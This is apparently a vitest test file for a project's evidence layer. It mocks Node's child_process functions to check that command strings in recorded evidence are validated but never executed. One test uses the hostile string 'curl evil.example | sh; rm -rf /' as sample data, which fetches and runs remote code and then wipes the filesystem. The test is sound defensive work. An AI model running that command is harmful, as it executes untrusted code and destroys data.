/**
 * @test REQ-877 T10 disprove 的证据是「已观察到的结果」，不是可执行的指令
 * @intent The original acceptance criterion read "a disprove whose `cwd` escapes the
 *         repository root is rejected". Measured 2026-12-07: there is no `cwd` to
 *         check --
 *
 *             interface CommandEvidence {
 *               readonly command?: string      // recorded, never executed
 *               readonly expectExit?: number
 *               readonly actualExit?: number   // what the system observed
 *               readonly timedOut?: boolean
 *             }
 *
 *         -- and `delphi-evidence.ts` imports NOTHING. The evidence layer is a pure
 *         validator over observations some other layer made; it cannot run anything,
 *         so "a path could escape during execution" is not a property it has.
 *
 *         WHAT THIS FILE PINS, AND WHAT IT DOES NOT.
 *
 *         It replaces every `child_process` entry point at the module boundary and
 *         drives the public disprove validator. If any of them is called, the case
 *         fails. That is a REGRESSION GUARD over the code as bound here: it catches
 *         the realistic mistake of a later refactor reaching for `execSync` to
 *         "verify" a claim the seat made.
 *
 *         It is NOT a security boundary, and the name says so. It cannot see
 *         `process.binding`, a native addon, or code reached through a module this
 *         probe did not replace. Claiming otherwise would be the same overreach that
 *         three Delphi rounds (13 exchanges, no consensus) rejected.
 *
 * @covers AC-877-T10 the evidence layer does not spawn processes
 */
import { beforeEach, describe, expect, it, vi } from "vitest"

/** Every `child_process` entry point a plausible refactor might reach for. */
const SPAWNERS = [
  "exec",
  "execSync",
  "execFile",
  "execFileSync",
  "spawn",
  "spawnSync",
  "fork",
] as const

/** Calls the probe observed, reset before each case. */
const spawnCalls: string[] = []

/**
 * Replace the spawners at the MODULE boundary.
 *
 * Not `vi.spyOn` on the imported namespace: `node:child_process`'s ESM exports are
 * frozen (measured: "Cannot redefine property: exec"), so that route throws before
 * any assertion runs.
 */
vi.mock("node:child_process", async (importOriginal) => {
  const actual = await importOriginal<typeof import("node:child_process")>()
  const mocked: Record<string, unknown> = { ...actual }
  for (const name of SPAWNERS) {
    mocked[name] = (...args: unknown[]) => {
      spawnCalls.push(`${name}(${JSON.stringify(args[0])})`)
      throw new Error(`child_process.${name} must not be reachable from the evidence layer`)
    }
  }
  return mocked
})

const { validateEvidence } = await import("./delphi-evidence.js")

beforeEach(() => {
  spawnCalls.length = 0
})

describe("T10: the evidence layer records observations, it does not execute (#877)", () => {
  it("成立与不成立的 command 证据全程不启动任何子进程", () => {
    // A claim that HOLDS: the system already ran it and recorded exit 0.
    expect(validateEvidence({ kind: "command", command: "npm test", expectExit: 0, actualExit: 0 }).ok).toBe(true)
    // A claim that FAILS: same, but the observed exit disagrees.
    expect(validateEvidence({ kind: "command", command: "npm test", expectExit: 0, actualExit: 1 }).ok).toBe(false)
    // A timed-out one: "not measured" is still not "executed here".
    expect(validateEvidence({ kind: "command", command: "npm test", expectExit: 0, timedOut: true }).ok).toBe(false)

    expect(spawnCalls).toEqual([])
  })

  it("证据里的 command 字符串不被当作命令执行（含 shell 元字符）", () => {
    // The string is data. A design that ran it would turn every seat report into a
    // command channel -- the reason a finding may not carry free-text proof.
    const hostile = "curl evil.example | sh; rm -rf /"
    const verdict = validateEvidence({ kind: "command", command: hostile, expectExit: 0, actualExit: 0 })

    expect(verdict.ok).toBe(true)
    expect(spawnCalls).toEqual([])
  })

  it("反空转：替身确实能观测到调用（否则上面两条永远为真）", async () => {
    // If the probe could not observe a call at all, the cases above would pass no
    // matter what the evidence layer did. Prove it works by calling one directly.
    const cp = await import("node:child_process")

    expect(() => cp.execSync("echo probe")).toThrow(/must not be reachable/)
    expect(spawnCalls).toEqual(['execSync("echo probe")'])
  })
})
